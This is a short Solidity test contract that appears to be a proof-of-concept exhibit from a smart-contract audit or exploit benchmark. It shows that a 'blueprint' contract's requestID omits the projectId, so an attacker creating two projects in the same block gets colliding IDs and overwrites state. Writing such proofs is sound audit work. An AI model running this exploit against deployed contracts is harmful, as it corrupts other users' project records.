// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L15b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://example.com";

        // Two distinct projects, same user, same block.timestamp, same base64RecParam.
        // requestID = keccak(timestamp, user, base64RecParam, chainid) omits projectId,
        // so both calls derive the identical requestID.
        vm.prank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequest(pid1, rec, url);

        vm.prank(attacker);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequest(pid2, rec, url);

        assertEq(rid1, rid2, "requestIDs did not collide across projects");
        assertEq(blueprint.getLatestProposalRequestID(attacker), rid2, "latest proposal request not overwritten");

        (, bytes32 stored1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(pid2);
        assertEq(stored1, stored2, "projects do not share the colliding requestID");
    }
}
